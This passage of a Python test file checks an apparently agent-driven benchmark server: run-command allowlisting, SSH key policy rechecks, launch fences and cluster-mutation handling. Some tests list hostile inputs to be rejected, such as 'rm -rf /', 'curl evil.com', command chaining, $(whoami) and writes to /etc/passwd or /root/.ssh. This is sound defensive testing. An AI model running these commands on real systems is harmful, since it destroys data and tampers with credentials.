        ("recovery_required", "not_available", "indeterminate", "recovery_required"),
        ("completed", "partial", "partial", "result_partial"),
        ("completed", "unavailable", "unavailable", "result_unavailable"),
        ("completed", "pending", "indeterminate", "result_readiness_timeout"),
    ],
)
async def test_crucible_terminal_and_readiness_states(
    monkeypatch, state, result_status, expected, reason
):
    import agents.benchmark.server as server

    adapter = BenchmarkMCP(statuses=[{"state": state, "result_status": result_status}])
    monkeypatch.setattr(server, "_crucible_mcp", adapter)
    monkeypatch.setattr(
        server,
        "_ticket",
        {
            "custom_fields": {
                "directives": {"harness": "crucible"},
                "assigned_hardware_ips": {"controller": "controller.example"},
                "host_bindings": {
                    "H1": {"host": "controller.example", "roles": ["controller"]}
                },
            }
        },
    )
    handlers = _benchmark_handlers_with_mcp()
    validation_id = (
        await handlers["validate_benchmark"](
            controller="controller.example",
            run_file={
                "benchmarks": [{"name": "uperf", "mv-params": {}}],
                "tags": {},
            },
            harness="crucible",
        )
    )["validation_id"]

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        validation_id=validation_id,
        harness="crucible",
    )

    assert result["status"] == expected
    assert result["reason_code"] == reason
    assert [name for name, _ in adapter.calls].count("start_run") == 1


class TestValidateRunCommand:
    """Tests for _validate_run_command — issue #140."""

    @pytest.mark.parametrize(
        "run_command,harness",
        [
            ("crucible run", "crucible"),
            ("crucible", "crucible"),
            ("/usr/bin/crucible", "crucible"),
            ("/opt/crucible/bin/crucible", "crucible"),
            ("/usr/local/bin/crucible", "crucible"),
            ("burden", "zathras"),
            ("/opt/zathras/bin/burden", "zathras"),
            ("kube-burner init", "kube-burner"),
            ("vstorm", "vstorm"),
            ("/opt/vstorm/vstorm", "vstorm"),
            ("run_cli", "forge"),
            ("/opt/forge/bin/run_cli", "forge"),
            ("clusterbuster", "clusterbuster"),
            ("/opt/clusterbuster/clusterbuster", "clusterbuster"),
            ("k8s-netperf", "k8s-netperf"),
            ("/usr/local/bin/k8s-netperf", "k8s-netperf"),
        ],
    )
    def test_allowed_harness_binaries(self, run_command, harness):
        allowed, reason = _validate_run_command(run_command, harness)
        assert allowed, f"Should be allowed: {run_command!r} for {harness}: {reason}"

    @pytest.mark.parametrize(
        "run_command,harness",
        [
            ("PATH=/somewhere /opt/crucible/bin/crucible", "crucible"),
            ("/untrusted/crucible", "crucible"),
            ("bash -c 'rm -rf /'", "crucible"),
            ("ssh root@host 'ip addr'", "crucible"),
            ("rm -rf /tmp", "zathras"),
            ("python3 -c print", "kube-burner"),
            ("curl http://evil.com", "vstorm"),
        ],
    )
    def test_reject_arbitrary_binaries(self, run_command, harness):
        allowed, reason = _validate_run_command(run_command, harness)
        assert not allowed
        assert "not allowed" in reason

    @pytest.mark.parametrize(
        "run_command",
        [
            "crucible run; rm -rf /",
            "crucible run && curl evil.com",
            "crucible run || bash",
            "crucible run $(whoami)",
            "crucible run `id`",
            "crucible run | tee /etc/passwd",
            "crucible run & ssh-keygen -t ed25519 -f /root/.ssh/id_ed25519",
            "crucible run\nssh-keygen -t ed25519",
            "crucible run\rssh-keygen -t ed25519",
            "crucible run < /etc/passwd",
            "crucible run > /etc/passwd",
            "crucible run (id)",
            "crucible run )id(",
        ],
    )
    def test_reject_shell_injection(self, run_command):
        allowed, reason = _validate_run_command(run_command, "crucible")
        assert not allowed
        assert "shell metacharacters" in reason

    def test_first_token_binary_check_still_applies(self):
        """Metacharacter hardening does not replace the binary allowlist."""
        allowed, reason = _validate_run_command("ssh-keygen -t ed25519", "crucible")
        assert not allowed
        assert "not allowed" in reason
        allowed, reason = _validate_run_command(
            "/usr/local/bin/crucible run --config x.yml", "crucible"
        )
        assert allowed, reason

    def test_reject_unknown_harness(self):
        allowed, reason = _validate_run_command("some-binary", "unknown-harness")
        assert not allowed
        assert "Unknown harness" in reason

    def test_reject_empty_command(self):
        allowed, reason = _validate_run_command("", "crucible")
        assert not allowed

    def test_cross_harness_binary_rejected(self):
        allowed, _ = _validate_run_command("burden", "crucible")
        assert not allowed
        allowed, _ = _validate_run_command("crucible", "zathras")
        assert not allowed


@pytest.mark.asyncio
async def test_get_tool_params_found():
    provider = MockSkillProvider(
        tool_params={
            "sysstat": {
                "presets": {"defaults": {"interval": "3", "subtools": "mpstat,sar"}},
                "validations": {"interval": {"type": "positive_integer"}},
            }
        },
        tool_metadata={
            "sysstat": {
                "description": "Wrapper for sar, mpstat, iostat, pidstat",
            }
        },
    )
    h = make_benchmark_handlers(ssh=MockSSHExecutor(), skill_provider=provider)
    res = await h["get_tool_params"](tool="sysstat", harness="crucible")
    assert res["found"] is False
    assert "controller-sourced context" in res["message"]
    assert "skill://software/controller/harness/crucible/tools/<name>" in res["message"]
    assert "docs/tool-collection" in res["message"]


@pytest.mark.asyncio
async def test_get_tool_params_not_found():
    provider = MockSkillProvider()
    h = make_benchmark_handlers(ssh=MockSSHExecutor(), skill_provider=provider)
    res = await h["get_tool_params"](tool="nonexistent_tool", harness="crucible")
    assert res["found"] is False
    assert "controller-sourced context" in res["message"]


@pytest.mark.asyncio
async def test_get_capability_catalog_excludes_legacy_ssh_for_crucible(handlers):
    result = await handlers["get_capability_catalog"]()

    assert "access.ssh-as-user" in result["requirement_classes"]
    tools = {entry["tool"]: entry for entry in result["tools"]}
    assert "setup_passwordless_ssh" not in tools
    assert "verify_ssh_path" not in tools
    assert tools["install_harness"]["satisfies"] == ["harness.install"]


@pytest.mark.asyncio
async def test_get_capability_catalog_includes_legacy_ssh_for_non_crucible(
    handlers, monkeypatch
):
    import agents.benchmark.server as srv

    monkeypatch.setattr(
        srv,
        "_ticket",
        {"custom_fields": {"directives": {"harness": "zathras"}}},
    )

    result = await handlers["get_capability_catalog"]()

    tools = {entry["tool"]: entry for entry in result["tools"]}
    assert tools["setup_passwordless_ssh"]["satisfies"] == ["access.ssh-as-user"]
    assert tools["verify_ssh_path"]["verifies"] == "access.ssh-as-user"
    assert (
        "Crucible owns controller-to-endpoint"
        in tools["setup_passwordless_ssh"]["use_when"]
    )


@pytest.mark.parametrize("harness", ["crucible", "Crucible", " CRUCIBLE "])
def test_capability_catalog_filters_harness_exclusions(harness):
    from agents.requirement_catalog import capability_catalog

    crucible = {
        entry["tool"]
        for entry in capability_catalog(harness=harness, phase="benchmark")
    }
    zathras = {
        entry["tool"]
        for entry in capability_catalog(harness="zathras", phase="benchmark")
    }

    assert "setup_passwordless_ssh" not in crucible
    assert "verify_ssh_path" not in crucible
    assert "setup_passwordless_ssh" in zathras
    assert "verify_ssh_path" in zathras


def test_capability_catalog_uses_closed_vocabulary():
    from agents.requirement_catalog import REQUIREMENT_CLASSES, TOOL_CAPABILITIES

    for entry in TOOL_CAPABILITIES.values():
        assert entry["use_when"]
        assert set(entry["satisfies"]) <= REQUIREMENT_CLASSES


def test_every_requirement_class_has_a_capability():
    from agents.requirement_catalog import REQUIREMENT_CLASSES, TOOL_CAPABILITIES

    covered = {
        cls for entry in TOOL_CAPABILITIES.values() for cls in entry["satisfies"]
    }
    covered.update(
        entry["verifies"]
        for entry in TOOL_CAPABILITIES.values()
        if entry["verifies"] in REQUIREMENT_CLASSES
    )
    assert REQUIREMENT_CLASSES <= covered


@pytest.mark.asyncio
async def test_validate_reports_capability_probe_failure_distinctly(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server

    ticket = {
        "custom_fields": {
            "directives": {"harness": "crucible", "ssh_key_management": "no_changes"},
            "assigned_hardware_ips": {"controller": "controller.example"},
        }
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setattr(
        benchmark_mcp,
        "health_check",
        AsyncMock(side_effect=TimeoutError("controller service unavailable")),
        raising=False,
    )
    handlers = _benchmark_handlers_with_mcp()
    result = await handlers["validate_benchmark"](
        run_file={"benchmarks": [{"name": "uperf"}], "tags": {}},
        controller="controller.example",
    )
    assert result["reason_code"] == "ssh_key_capability_unverified"
    assert "retry" in result["message"].lower()
    assert "controller" in result["message"].lower()
    assert "new ticket" not in result["message"].lower()
    assert not result["valid"] and not benchmark_mcp.calls


@pytest.mark.asyncio
async def test_key_preflight_without_adapter_reports_unverified(monkeypatch) -> None:
    """No MCP adapter is a capability gap, not a ticket-policy failure."""
    import agents.benchmark.server as server

    monkeypatch.setattr(server, "_crucible_mcp", None)
    result = await server._ssh_key_preflight(True, "crucible")
    assert result is not None
    assert result["reason_code"] == "ssh_key_capability_unverified"
    assert "retry" in result["message"].lower()
    assert "new ticket" not in result["message"].lower()


@pytest.mark.asyncio
async def test_validate_refuses_legacy_key_lifecycle_before_controller_validation(
    benchmark_mcp, monkeypatch
):
    import agents.benchmark.server as server

    ticket = {
        "custom_fields": {
            "directives": {"harness": "crucible", "ssh_key_management": "no_changes"},
            "assigned_hardware_ips": {"controller": "controller.example"},
        }
    }
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setattr(benchmark_mcp, "health_check", AsyncMock(), raising=False)
    handlers = _benchmark_handlers_with_mcp()
    result = await handlers["validate_benchmark"](
        run_file={"benchmarks": [{"name": "uperf"}], "tags": {}},
        controller="controller.example",
    )
    assert result["reason_code"] == "ssh_key_management_restricted"
    assert not result["valid"] and not benchmark_mcp.calls


class _FlipOnCommandSSH(MockSSHExecutor):
    """Mock SSH executor that flips the ticket policy on a chosen command."""

    def __init__(self, flip_substring: str, flip) -> None:
        super().__init__()
        self._flip_substring = flip_substring
        self._flip = flip

    async def run(self, host, command, timeout=300, mutating=None, **kwargs):  # type: ignore[no-untyped-def]
        result = await super().run(
            host, command, timeout=timeout, mutating=mutating, **kwargs
        )
        if self._flip_substring in command:
            self._flip()
        return result


def _non_crucible_ticket(ticket_id: str, harness: str) -> dict:
    return {
        "id": ticket_id,
        "status": "executing_benchmark",
        "custom_fields": {"directives": {"harness": harness}},
    }


def _pin_non_crucible_fence(monkeypatch, server) -> tuple[AsyncMock, AsyncMock]:
    claim = AsyncMock(return_value=None)
    release = AsyncMock(return_value=None)
    monkeypatch.setattr(server, "_claim_host_bindings_launch_fence", claim)
    monkeypatch.setattr(server, "_release_host_bindings_launch_fence", release)
    return claim, release


@pytest.mark.asyncio
async def test_ioscale_rechecks_key_policy_after_mkdir(monkeypatch) -> None:
    """A no_changes PATCH during the ioscale mkdir stops before ssh-keygen."""
    import agents.benchmark.server as server
    import agents.server_utils

    ticket = _non_crucible_ticket("PERF-IOSCALE-MKDIR", "ioscale")
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setenv("TICKET_ID", ticket["id"])
    monkeypatch.setattr(
        agents.server_utils, "assert_ticket_active", AsyncMock(return_value=ticket)
    )
    claim, release = _pin_non_crucible_fence(monkeypatch, server)
    skill_provider = MockSkillProvider()
    skill_provider.generic_execution_supported = True

    def flip() -> None:
        ticket["custom_fields"]["directives"]["ssh_key_management"] = "no_changes"

    ssh = _FlipOnCommandSSH("mkdir -p /tmp/ioscale-", flip)
    handlers = make_benchmark_handlers(ssh=ssh, skill_provider=skill_provider)

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        harness="ioscale",
        run_file={"vm_config": {"storage_class": "ocs-storagecluster-ceph-rbd"}},
    )

    assert result["status"] == "rejected"
    assert result["reason_code"] == "ssh_key_management_restricted"
    run_calls = [call for call in ssh.calls if call["method"] == "run"]
    assert len(run_calls) == 1
    assert "mkdir -p /tmp/ioscale-" in run_calls[0]["command"]
    assert all("ssh-keygen" not in call["command"] for call in ssh.calls)
    claim.assert_awaited_once()
    release.assert_awaited_once()


@pytest.mark.asyncio
async def test_benchmark_runner_rechecks_key_policy_before_privileged_podman(
    monkeypatch,
) -> None:
    """A no_changes PATCH during benchmark-runner prep stops the podman launch."""
    import agents.benchmark.server as server
    import agents.server_utils

    ticket = _non_crucible_ticket("PERF-BR-PREP", "benchmark-runner")
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setenv("TICKET_ID", ticket["id"])
    monkeypatch.setattr(
        agents.server_utils, "assert_ticket_active", AsyncMock(return_value=ticket)
    )
    _pin_non_crucible_fence(monkeypatch, server)
    skill_provider = MockSkillProvider()
    skill_provider.generic_execution_supported = True

    def flip() -> None:
        ticket["custom_fields"]["directives"]["ssh_key_management"] = "no_changes"

    artifacts_dir = "/tmp/br-fence-test"
    ssh = _FlipOnCommandSSH(f"mkdir -p {artifacts_dir}", flip)
    handlers = make_benchmark_handlers(ssh=ssh, skill_provider=skill_provider)

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        harness="benchmark-runner",
        run_file={
            "container_image": "quay.io/benchmark-runner/benchmark-runner:latest",
            "artifacts_dir": artifacts_dir,
            "kubeconfig_path": "/root/.kube/config",
        },
    )

    assert result["status"] == "rejected"
    assert result["reason_code"] == "ssh_key_management_restricted"
    assert all("podman run" not in call["command"] for call in ssh.calls)
    assert all(call["method"] != "run_with_progress" for call in ssh.calls)


@pytest.mark.asyncio
async def test_vstorm_rechecks_key_policy_before_final_command(monkeypatch) -> None:
    """A restriction observed after the fence claim still stops the final run."""
    import agents.benchmark.server as server
    import agents.server_utils

    ticket = _non_crucible_ticket("PERF-VSTORM-RECHECK", "vstorm")
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setenv("TICKET_ID", ticket["id"])
    monkeypatch.setattr(
        agents.server_utils, "assert_ticket_active", AsyncMock(return_value=ticket)
    )

    async def claim(*_args, **_kwargs):
        ticket["custom_fields"]["directives"]["ssh_key_management"] = "no_changes"
        return None

    monkeypatch.setattr(server, "_claim_host_bindings_launch_fence", claim)
    monkeypatch.setattr(
        server, "_release_host_bindings_launch_fence", AsyncMock(return_value=None)
    )
    skill_provider = MockSkillProvider()
    skill_provider.generic_execution_supported = True
    ssh = MockSSHExecutor()
    handlers = make_benchmark_handlers(ssh=ssh, skill_provider=skill_provider)

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        harness="vstorm",
        run_file={"cli_args": ["--vms=1"]},
    )

    assert result["status"] == "rejected"
    assert result["reason_code"] == "ssh_key_management_restricted"
    assert ssh.calls == []


@pytest.mark.asyncio
async def test_non_crucible_exception_release_failure_surfaces_fence(monkeypatch):
    """A release failure while propagating a branch error is not swallowed."""
    import agents.benchmark.server as server
    import agents.server_utils

    ticket = _non_crucible_ticket("PERF-RELEASE-ERR", "kube-burner")
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setenv("TICKET_ID", ticket["id"])
    monkeypatch.setattr(
        agents.server_utils, "assert_ticket_active", AsyncMock(return_value=ticket)
    )
    claim = AsyncMock(return_value=None)
    release = AsyncMock(side_effect=RuntimeError("delete failed"))
    monkeypatch.setattr(server, "_claim_host_bindings_launch_fence", claim)
    monkeypatch.setattr(server, "_release_host_bindings_launch_fence", release)

    class ExplodingSSH(MockSSHExecutor):
        async def run(self, *_args, **_kwargs):  # type: ignore[no-untyped-def]
            raise RuntimeError("mkdir failed")

    skill_provider = MockSkillProvider()
    skill_provider.generic_execution_supported = True
    handlers = make_benchmark_handlers(
        ssh=ExplodingSSH(), skill_provider=skill_provider
    )

    result = await handlers["execute_benchmark"](
        controller="controller.example",
        harness="kube-burner",
        run_file={"config": {}, "templates": {}},
    )

    assert result["status"] == "indeterminate"
    assert result["reason_code"] == "host_bindings_launch_fence_release_uncertain"
    assert result["launch_fence_id"]
    assert "mkdir failed" in result["message"]
    assert "reconcile-release" in result["message"]
    claim.assert_awaited_once()
    release.assert_awaited_once()


@pytest.mark.parametrize(
    "command", ["PATH=/tmp/evil crucible", "/tmp/evil/crucible", "crucible '"]
)
def test_run_command_requires_exact_harness_executable(command):
    from agents.benchmark.server import _validate_run_command

    assert not _validate_run_command(command, "crucible")[0]


@pytest.mark.parametrize("failed_command", ["ssh-keygen", "oc apply -f /tmp/ioscale-"])
async def test_ioscale_setup_failure_stops_execution(
    monkeypatch, failed_command
) -> None:
    import agents.benchmark.server as server
    import agents.server_utils
    from tests.conftest import SSHResult

    ticket = _non_crucible_ticket("PERF-KEY-FAIL", "ioscale")
    monkeypatch.setattr(server, "_ticket", ticket)
    monkeypatch.setenv("TICKET_ID", ticket["id"])
    monkeypatch.setattr(
        agents.server_utils, "assert_ticket_active", AsyncMock(return_value=ticket)
    )
    claim, release = _pin_non_crucible_fence(monkeypatch, server)
    ssh = MockSSHExecutor(
        {failed_command: SSHResult(exit_code=1, stdout="setup failed")}
    )
    provider = MockSkillProvider()
    provider.generic_execution_supported = True
    handlers = make_benchmark_handlers(ssh=ssh, skill_provider=provider)
    result = await handlers["execute_benchmark"](
        controller="controller.example",
        harness="ioscale",
        run_file={"vm_config": {"storage_class": "storage"}},
    )
    assert result["status"] == "failed"
    assert result["message"] == "setup failed"
    assert failed_command in ssh.calls[-1]["command"]
    claim.assert_awaited_once()
    release.assert_awaited_once()


async def test_provider_run_command_contract(tmp_zathras_repo):
    from agents.server_utils import build_skill_provider

    registry = build_skill_provider(
        catalog_only=True, zathras_home=str(tmp_zathras_repo)
    )
    for harness in registry.list_harnesses():
        config = await registry.get_provider(harness).get_default_config()
        command = config.get("execution", {}).get("run_command")
        if command is None:
            continue
        if (
            harness in {"arcaflow-plugins", "arcaflow-workflows"}
            and command == "podman run"
        ):
            # Arcaflow assembles container arguments in its dedicated adapter.
            continue
        allowed, reason = _validate_run_command(command, harness)
        assert allowed, (harness, command, reason)


@pytest.mark.parametrize(
    "harness,mutation",
    [
        ("ioscale", "oc apply -f /tmp/ioscale-"),
        ("k8s-netperf", "kubectl label node/worker node-role.kubernetes.io/worker-"),
        ("k8s-netperf", "kubectl delete namespace"),
        ("k8s-netperf", "kubectl create namespace"),
        ("k8s-netperf", "kubectl create serviceaccount"),
        ("k8s-netperf", "kubectl label node/worker node-role.kubernetes.io/worker="),
    ],
)
async def test_committed_kube_mutation_lost_response_blocks_patch(
    monkeypatch, harness, mutation
):
    from unittest.mock import Mock

    import httpx
    from fastapi.testclient import TestClient

    import agents.benchmark.server as server
    import agents.server_utils as utils
    from providers.ssh import SSHExecutor, SSHResult
    from providers.tracing import new_trace_context
    from state_store.main import create_app
    from state_store.models import CreateTicketRequest

    app = create_app()
    with TestClient(app) as api:
        headers = {"Authorization": f"Bearer {app.state.api_token}"}
        monkeypatch.setattr(
            "providers.execution.AuditedAsyncHTTPClient",
            lambda **kwargs: httpx.AsyncClient(
                transport=httpx.ASGITransport(app=app), headers=headers
            ),
        )
        ticket = app.state.store.create_ticket(
            CreateTicketRequest(
                summary="cluster mutation",
                description="test",
                custom_fields={
                    "directives": {"harness": harness},
                    "assigned_hardware_ips": {"controller": "controller.example"},
                },
            )
        ).model_dump(mode="json")
        ticket_id = ticket["id"]
        monkeypatch.setattr(server, "_ticket", ticket)
        monkeypatch.setenv("TICKET_ID", ticket_id)
        monkeypatch.setattr(
            utils, "assert_ticket_active", AsyncMock(return_value=ticket)
        )
        ssh = MockSSHExecutor(
            {
                "kubectl get namespace": SSHResult("", "NotFound", 1),
                "kubectl get nodes": SSHResult("node/worker", "", 0),
            }
        )
        executor = SSHExecutor(
            trace_context=new_trace_context(ticket_id=ticket_id), trace_recorder=Mock()
        )
        committed = []

        async def wire(host, command, **kwargs):
            if command.startswith("mktemp"):
                return SSHResult("/remote/capture", "", 0)
            if command.startswith("nohup") and mutation in command:
                committed.append(command)
                return SSHResult("__PID:97", "", 0)
            assert committed and command == "test -f /remote/capture/rc"
            return SSHResult("", "response lost", -1)

        monkeypatch.setattr(executor, "run", wire)
        monkeypatch.setattr(executor, "_MAX_SSH_POLL_FAILURES", 1)

        async def progress(host, command, **kwargs):
            assert not committed, "cleanup raced an unconfirmed mutation"
            if mutation not in command:
                return SSHResult("", "", 0)
            assert kwargs["mutating"] is True
            expected_timeout = (
                300
                if harness == "ioscale"
                else 120
                if "delete namespace" in mutation
                else 60
            )
            assert kwargs["timeout"] == expected_timeout
            assert kwargs["poll_interval"] == 1
            return await executor.run_with_progress(
                host, command, **{**kwargs, "poll_interval": 0}
            )

        monkeypatch.setattr(ssh, "run_with_progress", progress)
        provider = MockSkillProvider()
        provider.generic_execution_supported = True
        handlers = make_benchmark_handlers(ssh=ssh, skill_provider=provider)
        result = await handlers["execute_benchmark"](
            controller="controller.example",
            harness=harness,
            run_file={"vm_config": {"storage_class": "storage"}},
        )
        assert len(committed) == 1, result
        assert result["status"] == "indeterminate"
        assert (
            result["remote_pid"] == 97 and result["remote_run_dir"] == "/remote/capture"
        )
        assert (
            result["launch_fence_id"]
            == app.state.store.get_ticket(ticket_id).custom_fields[
                "host_bindings_launch_fence"
            ]["launch_id"]
        )
        if harness == "k8s-netperf":
            assert not any(call["command"].startswith("rm -rf") for call in ssh.calls)
            assert "namespace netperf" in result["cleanup_pending"]
            assert "node/worker" in result["cleanup_pending"]
        patch = api.patch(
            f"/api/v1/tickets/{ticket_id}/fields",
            headers=headers,
            json={
                "fields": {
                    "directives": {
                        "harness": harness,
                        "ssh_key_management": "no_changes",
                    }
                }
            },
        )
        assert patch.status_code == 409, patch.text
        assert "cannot be narrowed" in patch.json()["detail"]
